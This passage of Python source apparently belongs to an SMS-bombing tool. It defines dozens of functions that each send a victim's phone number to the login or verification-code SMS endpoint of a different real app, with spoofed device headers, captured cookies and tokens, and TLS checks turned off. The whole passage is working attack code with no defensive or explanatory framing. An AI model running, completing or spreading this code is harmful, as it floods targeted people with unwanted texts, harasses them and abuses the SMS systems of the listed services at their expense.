    headers = {'User-Agent': 'okhttp/4.12.0', 'Accept-Encoding': 'gzip', 'x-market': 'qh', 'content-length': '0'}
    try:
        return requests.post(url, params=params, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_035_fly_daoran(phone):
    url = 'https://fly.daoran.tv/API_UBP/send/login/code'
    payload = {'phoneNumber': phone, 'project': 'lyhxcx', 'userId': '215d049b47e9e4f4666bf96848ad2775', 'sign': 'MmhTLnUjLLHi48rk9zwBANI3OX3f5EffDpHK7XK6pDYsKlViUBkEq2L3rvuB9paLIxg/fdNDY3DZ/pO3447Ipg==', 'item': 'o3'}
    headers = {'User-Agent': 'okhttp/3.12.10', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'md5': 'SkvyrWqK9QHTdCT12Rhxunjx+WwMTe9y4KwgeASFDhbYabRSPskR0Q==', 'sign': 'MmhTLnUjLLHi48rk9zwBANI3OX3f5EffDpHK7XK6pDYsKlViUBkEq2L3rvuB9paLIxg/fdNDY3DZ/pO3447Ipg==', 'project': 'lyhxcx', 'item': 'o3', 'Content-Type': 'application/json; charset=UTF-8', 'Cookie': 'JSESSIONID=D0EAFF1A08B9B982AFBF962462F46C7C'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_036_wdjapi_qingk(phone):
    url = 'https://wdjapi.qingk.cn/login/sendVerifyCode'
    params = {'phoneNum': phone, 'yy_appid': '1001', 'passid': '10001', 'package_name': 'com.haikan.hicontheater', 'version_code': '213', 'version_name': '2.1.3', 'idfv': '', 'android_id': 'b8f5f1f428a19f6c', 'platform': 'android'}
    headers = {'User-Agent': 'Dart/3.8 (dart:io)', 'Accept-Encoding': 'gzip', 'udid': '1e71e49635030cf628e3518d2b7f5dcb30d75e167dd2f96f875007da4a2e4b04'}
    try:
        return requests.get(url, params=params, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_037_appapi_whhsxxgs(phone):
    url = 'https://appapi.whhsxxgs.top/App/SendSMS'
    params = {'mobile': phone}
    headers = {'User-Agent': 'okhttp/4.12.0', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'X-Market': 'JM', 'Content-Length': '0', 'Cookie': '7ba146e1-21d1-4db6-a404-2934e42eab1c=9f8eeeecba2ae1677ce7ab38eef42179'}
    try:
        return requests.post(url, params=params, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_038_shengyinjiazhi(phone):
    url = 'https://www.shengyinjiazhi.com/api/captchaSms'
    payload = {'phonenumber': phone}
    headers = {'User-Agent': 'uni-app-x/5.04', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'authorization': 'Bearer', 'Content-Type': 'application/json; charset=utf-8'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_039_cloud_ace_bot(phone):
    url = 'https://cloud.ace-bot.cn/api/user/InviteRegSendSms'
    data = {'tel': phone, 'skip_existence_check': 'false', 'skip_claim_check': 'false', 'invited': '658449'}
    headers = {'Host': 'cloud.ace-bot.cn', 'Connection': 'keep-alive', 'sec-ch-ua-platform': '"Linux"', 'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.6778.200 Safari/537.36 VivoBrowser/6.0.0.7 DeviceType/tablet', 'Accept': 'application/json, text/plain, */*', 'sec-ch-ua': '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"', 'Content-Type': 'application/x-www-form-urlencoded', 'sec-ch-ua-mobile': '?0', 'Origin': 'https://cloud.ace-bot.cn', 'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://cloud.ace-bot.cn/', 'Accept-Encoding': 'gzip, deflate, br, zstd', 'Accept-Language': 'zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_040_xiawen_tv(phone):
    url = f'https://api.xiawen.tv/api/v1/user/sendsms/forLogin?countryCallingCode=%2B86&phoneNumber={phone}'
    headers = {'version': 'a_22590', 'version-name': '1.7.4', 'channel': 'vivo', 'app-type': 'ztv', 'User-Agent': 'ZTV/1.7.4 (iPA2375; Android 14; Scale/2.00)', 'said': '247eb0d5160bb45f', 'di': 'uTbdelO9VSZGqn0xXzUetBb9B5uMfBt0xtmhY4cehPw=', 'rp': 'NpC8e5Kk7f4eVGj19AYEU3ip8uU6SY9ivpWcBjtGqdmp6tJqG8iuLepBAOxK3OMlGJFC2G1l3bHN3L37Zmp6KbCIo6o5jpCpK/kWYLbdCjItTpfIeOMbiOfvYO76lj59pvSABU687lYsAwjnqH3l695jPXL3fyLFkuS0KT8ZZ9452I1aS/Smq+KQlFDC2ZCSERAJNTrwH2EXr9xOv5jAjJc1SgPidLPr1HpWXPjl+ndzbdreB3sSupkgN1Z7/LtCpPcKK7mrV6sW1VdComgFKgQ2S52oiPlPFS3UL4JTyiwdsiEJ3qzV2EBMt0qQiAuZUHIDSg1n9L7EKlJTIY7MzIK0b1/uz4YsA1r9zF1QYZFGyfER9GLJjuNoYk+BMa9Tv1BnrNrtKrmrBRyPtYX8upL7iyZWl0KXhpOeboW5FYl5UE4yNGeA5rpWqsz8/UAyxrabLEI5dbGFc45xBPceM+zlFFSViwqSuhd2n0CYXTOiHzzf/ewtbAQkppxlj7pmWQgn+4ud+T/AMjhC0dG0kQ==', 'Host': 'api.xiawen.tv', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    try:
        return requests.get(url, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_041_mec_yto(phone):
    url = 'https://mec.yto.net.cn/api/loginsendsms'
    params = {'username': phone}
    payload = {'username': phone}
    headers = {'Accept': 'application/json', 'source': 'ANDROID', 'Accept-Language': 'zh_CN', 'jwt-token': '', 'Content-Type': 'application/json; charset=UTF-8', 'Host': 'mec.yto.net.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.12.0'}
    try:
        return requests.post(url, params=params, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_042_xizai(phone):
    url = 'https://www.xizai.com/trade/api/sendvcode'
    params = {'phone': phone, 'sType': '1', 'netType': '99427538', 'vp': '7CE9F23021E07E7E6AEFF0739774D337'}
    try:
        return requests.get(url, params=params, timeout=15, verify=False)
    except:
        pass

def ep_043_epiaom(phone):
    url = 'https://m.epiaom.com/project2/web/'
    params = {'r': '/portal/User-getVcode'}
    data = {'type': 'sms', 'phone': phone, 'on': 'login'}
    headers = {'User-Agent': 'okhttp/3.10.0', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    try:
        return requests.post(url, params=params, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_044_api_cn01_tange365(phone):
    url = 'https://api-cn01.tange365.com/app/user/captcha/send'
    payload = {'X-Tg-App-Sdk-Version': '22098', 'X-Tg-Sdk-Version': '22098', 'app_version_no': '31489', 'appid': '5920020', 'appstore': 'default', 'area_code': '86', 'country_code': 'CN', 'language': 'zh-cn', 'pkgname': 'com.tange365.icam365', 'platform': 'android', 'scene': 'REGISTER', 'username': phone, 'version': '3.61.4', 'version_no': '31489'}
    headers = {'User-Agent': 'okhttp/4.10.0', 'Accept-Encoding': 'gzip', 'content-type': 'application/json; charset=UTF-8'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_045_bds_api_cn_baseus(phone):
    url = 'https://bds-api-cn.baseus.cn/app/account/sendSms'
    data = {'mobile': phone, 'type': '2'}
    headers = {'User-Agent': 'okhttp/4.11.0', 'Accept-Encoding': 'gzip', 'platform': '1', 'auth': '', 'osversion': '16', 'brand': 'OnePlus', 'model': 'PJE110', 'lang': 'zh_CN', 'appversion': '2.13.1', 'versioncode': '172', 'channel': 'oppo', 'env': 'CN', 'cache-control': 'no-cache'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_046_api_game_duodian(phone):
    url = 'https://api-game.duodian.cn/api/account/sendVCode'
    data = {'phone': phone, 'type': '0'}
    headers = {'User-Agent': 'Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36', 'Accept-Encoding': 'gzip', 'token': 'mO6wMb6+aAoXqM6EP7XuzWlCl/9Bb2L6TyNPaFul8oLyooEM11nl/YO0P2GtE9d/0cc/9yjyF18mc7pncw9dQA==', 'deviceid': '9f6748d0a1f1456cbbf0f3ff4c0a7c0f', 'devicetoken': '1D3B4F41B58F48B276D7B66211680A0EA75CEBC3', 'x-versioncode': '3.3.4', 'x-versionnumber': '349', 'screenwidth': '1080', 'x-channel': 'freeoppo', 'devicebrand': 'OnePlus', 'androidid': '5dc50c268766b0b6', 'packagename': 'com.duodian.freehire', 'model': 'PJE110', 'systemversion': '16', 'mainversion': '3.0.6', 'lebianversioncode': '1780398491', 'source': 'android', 'x-apptype': '0', 'buildpacktime': '2026-06-02 19:08:11', 'vendorsystemversion': 'unknown'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_047_eyasapi_job5156(phone):
    url = 'https://eyasapi.job5156.com/verify/dynamic/login'
    params = {'mobile': phone, 'isCheckAccount': 'false'}
    headers = {'User-Agent': 'Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'appType': 'app', 'posTypeNewFlag': 'true', 'version': '2.0', 'Cookie': 'area=14010000;appType=app;appVersion=android-11.27.0;uuid=a11619ed-722d-4565-a85f-30ffc1773157;os=android-16;hardware=PJE110;accountFrom=5010016;sensors_distinct_id=6a0d60cde991dc2a;oaid=F1B4E3F9825A4A4DB468EBF1CA0FD6C38d167affd63c32abfa58766cb5017157;'}
    try:
        return requests.get(url, params=params, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_048_jzmerchant_passportweb_dao(phone):
    url = 'https://jzmerchant-passportweb.daojia.com/mobile/getcode'
    params = {'uid': '', 'bu': '1011', 'mobile': phone, 'newVersion': '1'}
    headers = {'User-Agent': 'okhttp/4.8.0', 'Accept-Encoding': 'gzip', 'imei-en': 'B18C3951EFDECEE24D3CBA5B037198642636CB1F7909E26C4D0DBC90288633E6E42202E76DC04D96F0EF77E94314F634', 'appversion': '9.4.40', 'c': '111aa95eae00bc5000314ad35586efe0', 'appbrand': 'OnePlus', 'os': 'android', 'i': '2', 'pmodel': 'PJE110', 'logintype': 'PassportLogin', 'appid': '30', 'from': 'ayi', 'androidosversion': '16', 'gpscityid': '2346', 'serviceid': '101', 'channelid': 'ayi_oppo', 'content-length': '0', 'Cookie': 'djfrtappversion=9.4.40;dj_imei_en=B18C3951EFDECEE24D3CBA5B037198642636CB1F7909E26C4D0DBC90288633E6E42202E76DC04D96F0EF77E94314F634;djbusiness=101;djclient=30;djcpassimei=ffffffff94e8f6f5ffffffffa1a4674b;dj_os=android;dj_mac=;djfrtimei_en=B18C3951EFDECEE24D3CBA5B037198642636CB1F7909E26C4D0DBC90288633E6E42202E76DC04D96F0EF77E94314F634;djfrtappid=58daojiaapp-ayi-android;djfrtimei=ffffffff94e8f6f5ffffffffa1a4674b;djcpassappid=jiazheng-android;dj_imei=ffffffff94e8f6f5ffffffffa1a4674b;djcpassimei_en=;; djfrtappversion=9.4.40; dj_imei_en=B18C3951EFDECEE24D3CBA5B037198642636CB1F7909E26C4D0DBC90288633E6E42202E76DC04D96F0EF77E94314F634; djbusiness=101; djclient=30; djcpassimei=ffffffff94e8f6f5ffffffffa1a4674b; dj_os=android; dj_mac=; djfrtimei_en=B18C3951EFDECEE24D3CBA5B037198642636CB1F7909E26C4D0DBC90288633E6E42202E76DC04D96F0EF77E94314F634; djfrtappid=58daojiaapp-ayi-android; djfrtimei=ffffffff94e8f6f5ffffffffa1a4674b; djcpassappid=jiazheng-android; dj_imei=ffffffff94e8f6f5ffffffffa1a4674b; djcpassimei_en='}
    try:
        return requests.post(url, params=params, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_049_jdapi_jd121(phone):
    url = 'https://jdapi.jd121.cn/uc/v2/getSMSCode'
    params = {'account': phone, 'sign_type': '1', 'use_type': '1'}
    headers = {'User-Agent': 'okhttp/4.9.0', 'Accept-Encoding': 'gzip', 'sourcetype': '1025', 'sdkint': '36', 'os': 'android', 'brand': 'OnePlus', 'model': 'PJE110', 'channeltype': 'oppo100_307_1025', 'versioncode': '84', 'versionname': 'v1.8.3', 'osversion': '16', 'username': ''}
    try:
        return requests.get(url, params=params, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_050_budingscan(phone):
    url = 'https://www.budingscan.com/server/send_msg'
    data = {'current_device': 'A-20a775079b7f9319da11ee72b56d1304b', 'phone': phone, 'nationCode': '86'}
    headers = {'User-Agent': 'okhttp/4.9.2', 'Accept': 'application/json;UTF-8', 'Accept-Encoding': 'gzip', 'X-AI-GATEWAY-APP-ID': '0717955433', 'X-AI-GATEWAY-TIMESTAMP': str(int(time.time())), 'X-AI-GATEWAY-NONCE': 'rcs4uqb70JDDl8Ga', 'X-AI-GATEWAY-SIGNED-HEADERS': 'x-ai-gateway-app-id;x-ai-gateway-timestamp;x-ai-gateway-nonce', 'X-AI-GATEWAY-SIGNATURE': '7Za843tmFVIhcrluKdwwaSTt9OKVxI/ALplxQBUOofc=', 'X-request-id': 'f8dd9d8d-5e2e-4cd9-8d46-38219c247d43', 'X-device-id': 'e088a208-68a9-11f1-b6b6-b49691e04e00', 'X-phone-id': 'A-20a775079b7f9319da11ee72b56d1304b', 'X-uid': '', 'Accept-Language': 'zh-CN', 'X-nation': 'China', 'X-phone-os': 'android', 'X-ver': '3.6.3.0_public', 'X-phone-name': 'PJE110', 'X-brand': 'OnePlus', 'X-package-name': 'com.wibo.bigbang.ocr', 'X-channel': 'oppo'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_051_ydcsmini_yundasys(phone):
    try:
        url = 'https://ydcsmini.yundasys.com/gateway/interface'
        v = str(int(time.time() * 1000))
        payload = {'appid': 'wsrkg5oi7wuxe7sk', 'version': 'V1.0', 'req_time': int(v), 'action': 'miniProgramService.miniProgramService.user.sendSms', 'option': not True, 'data': {'phone': phone}}
        headers = {'Host': 'ydcsmini.yundasys.com', 'Connection': 'keep-alive', 'charset': 'utf-8', 'User-Agent': 'Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36', 'content-type': 'application/json', 'Accept-Encoding': 'gzip,compress,br,deflate', 'Referer': 'https://servicewechat.com/wx5e4e67fa47cfe658/351/page-frame.html'}
        requests.post(url, headers=headers, json=payload, timeout=10, verify=False)
    except:
        pass

def ep_052_service_account_qiuxiang(phone):
    url = 'https://service-account.qiuxiang.tech/api/sms/bao'
    params = {'phone': phone}
    headers = {'Authorization': '', 'App-Ver': '1.1.51.8', 'DeviceId': '97593b844370ce7adf3985123c81b89c122629a7e443ff70700866f66279391d', 'Os-Platform': 'android', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Host': 'service-account.qiuxiang.tech', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Cookie': 'acw_tc=7030ae0b17818582157593157ef90b97424259e6d2cc6bf8323f0acc0b; cdn_sec_tc=7030ae0b17818582157593157ef90b97424259e6d2cc6bf8323f0acc0b'}
    try:
        return requests.get(url, params=params, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_053_cdrtc(phone):
    url = 'https://www.cdrtc.cn/anvrnumapi/vrnumbera/auth/sendAuthCode'
    data = {'mobile': phone, 'type': 'bind'}
    headers = {'Accept-Language': 'zh-CN,zh;q=0.8', 'User-Agent': 'okhttp-okgo/jeasonlzy', 'apiInfo': '{"brand":"vivo","buildVersion":"5","channel":"4","model":"iPA2375","osInfo":"Jovi OSDPD2221_A_14.1.7.31.W10.V000L1","phone":"","plat":"android","version":"1.1.2","userId":346421,"platformCode":"android"}', 'Authorization': 'Bearer eyJraWQiOiIzNDY0MjFfMSIsInR5cCI6IkpXVCIsImFsZyI6IkhTMjU2In0.eyJpc3MiOiJ4eHh4eHgiLCJleHAiOjM5Mjk0NDUxNTB9.fnm-zQYDptTtnD0Y_sU29H-xaEgR-9DLPaqYUanWNa8', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'www.cdrtc.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_054_101_42(phone):
    url = 'http://101.42.133.143:6001/api/datacenter/sms/getVerificationCode'
    params = {'phoneOn': phone}
    headers = {'channel': '3', 'deviceId': 'e14e30ccfddeee01', 'packageName': 'com.xhhz.sxmcthm', 'oaid': '97593b844370ce7adf3985123c81b89c122629a7e443ff70700866f66279391d', 'deviceType': 'VIVO', 'osVersion': 'iPA2375', 'androidVersionCode': '2', 'androidSysVersion': '14', 'networkType': 'WIFI', 'accessType': '0', 'isSimCard': '1', 'vpn': '1', 'matchPackage': '0', 'Content-Type': 'application/json', 'Content-Length': '0', 'Host': '101.42.133.143:6001', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.9.1'}
    try:
        return requests.post(url, params=params, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_055_iot_app_supor(phone):
    url = 'https://iot-app.supor.com/iot/app/v1/user/sendSmsCode'
    payload = {'areaCode': '+86', 'mobile': phone}
    headers = {'token-header': 'Authorization', 'Authorization': 'Bearer', 'uniqueId': 'ANDROID-00000000-79b3-90c2-0000-000079b390c2', 'appVersion': '3.6.2', 'source': 'ANDROID', 'lat': '', 'lon': '', 'Content-Type': 'application/json; charset=UTF-8', 'Host': 'iot-app.supor.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.14.9'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_056_qingjava_qingchunshidai(phone):
    url = 'https://qingjava.qingchunshidai.com/wsapi/noLogin/sendLoginCodeMsg'
    params = {'phone': phone}
    headers = {'X-Platform': 'uni-app', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Content-Length': '0', 'Host': 'qingjava.qingchunshidai.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    try:
        return requests.post(url, params=params, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_057_portal_fluga(phone):
    url = 'https://portal.fluga.com/AppPortal/getSmsValidCode'
    params = {'osType': 'android', 'version': '3.4.0', 'lang': 'zh'}
    data = {'areaId': '1', 'mobile': phone, 'type': '3'}
    headers = {'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'portal.fluga.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.9.1'}
    try:
        return requests.post(url, params=params, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_058_kaishisong(phone):
    url = 'https://app.kaishisong.com/send_sms_code'
    data = {'type': '1', 'tel': phone, 'client_type': '2', 'sms_secret': '6f7010c4005cd91e2ba7f237644e7f2e'}
    headers = {'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'app.kaishisong.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.12.12'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_059_sxweiyong(phone):
    url = 'https://api.sxweiyong.com/qmd/sms'
    params = {'phone': phone}
    headers = {'Authorization': '', 'deviceType': 'android', 'device': 'DEVICE:vivo, MODEL: iPA2375, SDK: 34, VERSION.RELEASE: 14, DISPLAY: DPD2221_A_14.1.7.31.W10.V000L1, FINGERPRINT: vivo/DPD2307/DPD2307:14/UP1A.231005.007/compiler03131033:user/release-keys, ID: UP1A.231005.007', 'version': '1.6.2', 'Host': 'api.sxweiyong.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.12.13'}
    try:
        return requests.get(url, params=params, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_060_vqiot(phone):
    url = 'https://api.app.vqiot.com/login/sendVerificationCode'
    v = str(int(time.time() * 1000))
    v2 = ''.join(random.choices(string.ascii_letters + string.digits, k=6))
    params = {'mobile': phone}
    headers = {'token': '', 'appId': 'sdbj6a8xhgwm', 'sign': '1fb04c0626cdae949c47a6f018366f3f', 'timestamp': v, 'nonce': v2, 'appPackageName': 'com.dqme.youge', 'version': 'v3.0', 'grayversion': '283722700600378019', 'Content-Length': '0', 'Host': 'api.app.vqiot.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.14.9'}
    try:
        return requests.post(url, params=params, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_061_zyj_gzjingzhen(phone):
    url = f'https://zyj.gzjingzhen.com/api/v2/sms/send?phone={phone}'
    headers = {'Authorization': '', 'Accept': 'application/json, text/plain, */*', 'distributorId': '2713', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json;c=utf-8;', 'Host': 'zyj.gzjingzhen.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    try:
        return requests.post(url, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_062_yangshif(phone):
    url = 'https://api.yangshif.com/v1/app/SendSmsCode'
    headers = {'X-Access-Token': '', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'api.yangshif.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.12.0'}
    data = {'mobile': phone}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_063_guard_duoqin(phone):
    url = 'https://guard.duoqin.com/app/code'
    params = {'phone': phone}
    headers = {'User-Agent': 'Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36 uni-app Html5Plus/1.0 (Immersed/40.0)', 'Connection': 'Keep-Alive', 'Accept': 'application/json, text/plain, */*', 'Accept-Encoding': 'gzip'}
    try:
        return requests.get(url, params=params, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_064_3985_site(phone):
    url = 'https://app.3985.site/stu-mob-mon-customer/api/v1/members/sendVCode'
    payload = {'phone': phone, 'channel': 'parent_oppo', 'versionCode': '62'}
    headers = {'User-Agent': 'okhttp/4.9.1', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Content-Type': 'application/json; charset=utf-8'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_065_api_game_zubajiezuhao(phone):
    url = 'https://api-game.zubajiezuhao.com/api/account/sendVCode'
    data = {'phone': phone, 'type': '0'}
    headers = {'User-Agent': 'Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36', 'Accept-Encoding': 'gzip', 'token': 'F+nFFZSjs28m7/JrEEH3nd+h49LUaCMV8WjMvVZKiWn02all8xZjUWkr+5iriqs/HrK7LtQTSIKziJFJeH6ftw==', 'deviceid': 'adfc6f1f9b4d4e7495822b74e1ae3d60', 'devicetoken': '7FCD6CE440D68B6FFA9C7FDB515C919972C3545C', 'x-versioncode': '1.0.5', 'x-versionnumber': '105', 'screenwidth': '1080', 'x-channel': 'zuhaohuoppo', 'devicebrand': 'OnePlus', 'androidid': '30df061e4147d019', 'packagename': 'com.ddxf.c.zhhu', 'model': 'PJE110', 'lebianversioncode': '105', 'systemversion': '16', 'vendorsystemversion': 'unknown'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_066_community_blackview4g(phone):
    url = 'http://community.blackview4g.com/community/api/verification-code/sms'
    params = {'': '', 'phone': phone}
    headers = {'User-Agent': 'okhttp/3.14.9', 'Connection': 'close', 'Accept-Encoding': 'gzip', 'App-Key': 'LingduCarLife', 'webp': 'true', 'Content-Length': '0'}
    try:
        return requests.post(url, params=params, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_067_niuche56(phone):
    url = 'https://api.niuche56.com/driver/get_sms'
    params = {'username': phone, 'type': 'type'}
    headers = {'User-Agent': 'okhttp/5.0.0-alpha.7', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'accessToken': '', 'deviceId': 'aeb1a9d9119a79e31c1f1224def54e1d', 'appVersion': 'Android 2.4.63', 'model': 'PJE110', 'cpu': '["arm64-v8a","armeabi-v7a","armeabi"]', 'sdk': '36', 'androidVersion': '16', 'brand': 'OnePlus', 'serial': 'unknown'}
    try:
        return requests.get(url, params=params, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_068_mallapipreview_qibingdaoji(phone):
    url = 'https://mallapipreview.qibingdaojia.com/smsSendService/sendSmsCaptcha'
    params = {'phoneNumber': phone}
    payload = {'templateCode': 'SMS_200181176', 'signName': '奇兵到家'}
    headers = {'User-Agent': 'Android;PJE110_16.0.3.500(CN01);OnePlus;PJE110;1080*2208;version:8.64.0', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Content-Type': 'application/json;charset=utf-8', 'X-CLIENT-ID': 'Android_SJ', 'X-TIMESTAMP': '1781951230534', 'X-APP-VERSION': '8.64.0'}
    try:
        return requests.post(url, params=params, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_069_job_sdjuliangnet(phone):
    url = 'https://job.sdjuliangnet.com/lanrenapi.php/index/sendsmsv2'
    data = {'api_city': '', 'api_device_id': '638335776674244', 'channel': '10', 'tel': phone, 'type': '1', 'app_id': '2', 'sub_channel': '', 'api_version_code': '120', 'api_dev': 'F1B4E3F9825A4A4DB468EBF1CA0FD6C38d167affd63c32abfa58766cb5017157'}
    headers = {'User-Agent': 'okhttp/5.0.0-alpha.2', 'Accept-Encoding': 'gzip'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_070_user_daojia(phone):
    url = 'https://user.daojia.com/mobile/getcode'
    params = {'cityid': '1'}
    data = {'uid': '', 'bu': '101', 'mobile': phone, 'newVersion': '1'}
    headers = {'User-Agent': 'Dalvik/2.1.0 (Linux; U; Android 16; PJE110 Build/TP1A.220905.001) jiazheng/android/9.4.10.0', 'Accept-Encoding': 'gzip', 'imei-en': 'B18C3951EFDECEE24D3CBA5B0371986417202C29D28E8294916A6DE80240E2EB2FAA02158B159002EAFC7E2BD144625E', 'c': 'c4334241404613668294f66c04b5c00f', 'mobile-board': 'PJE110', 'mobile': '', 'modle': '', 'i': '1', 'd-version': '9.4.10.0', 'cityid': '1', 'version': '9.4.10.0', 'uidmi': '', 'nonce': '19706709-29b2-4e96-9813-33dbebe88e55', 'token': '', 'uid': '', 'caller': 'djandroid', 'imei-real-en': '', 'appid': '22', 'd-appid': '101', 'channelid': 'oppo', 'mobile-version': '16', 'timestamp': '1781951904261', 'Cookie': 'djfrtappversion=9.4.10.0;dj_imei_en=B18C3951EFDECEE24D3CBA5B0371986417202C29D28E8294916A6DE80240E2EB2FAA02158B159002EAFC7E2BD144625E;dj_log_uuid=fd94e554f70a49b1a74e202e9efdc21a;dj_cityid=1;djclient=22;dj_scwidth=1080;dj_os=android;dj_location_detail=%E4%BA%94%E9%81%93%E5%8F%A3;djfrtimei_en=B18C3951EFDECEE24D3CBA5B0371986417202C29D28E8294916A6DE80240E2EB2FAA02158B159002EAFC7E2BD144625E;djfrtappid=58daojiaapp-jiazheng-android;dj_scheight=2208;dj_addr_id=%E6%B5%B7%E6%B7%80%E5%8C%BA;dj_usergroup=1;dj_bideviceid_en=;app_location=0,0;dj_appversion=9.4.10.0;dj_current_cityid=;djbusiness=101;isNewUser=0;app_usergroup=1;dj_current_location_detail=;dj_current_cityname=;dj_appid=22;dj_appchannel=oppo;dj_current_location=%2C;djfrtimei=ffffffff94e8f6f5000000001a248dd9;dj_cityname=%E5%8C%97%E4%BA%AC;dj_appname=58daojiaapp-jiazheng-android;dj_location=116.3367130000%2C39.9930060000;'}
    try:
        return requests.post(url, params=params, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_071_prd_xlcd_guoheng(phone):
    url = 'https://prd-xlcd.guoheng.com.cn/cdt-charge/auth/sms/code'
    params = {'unionId': ''}
    payload = {'phone': phone, 'type': 1, 'validate': ''}
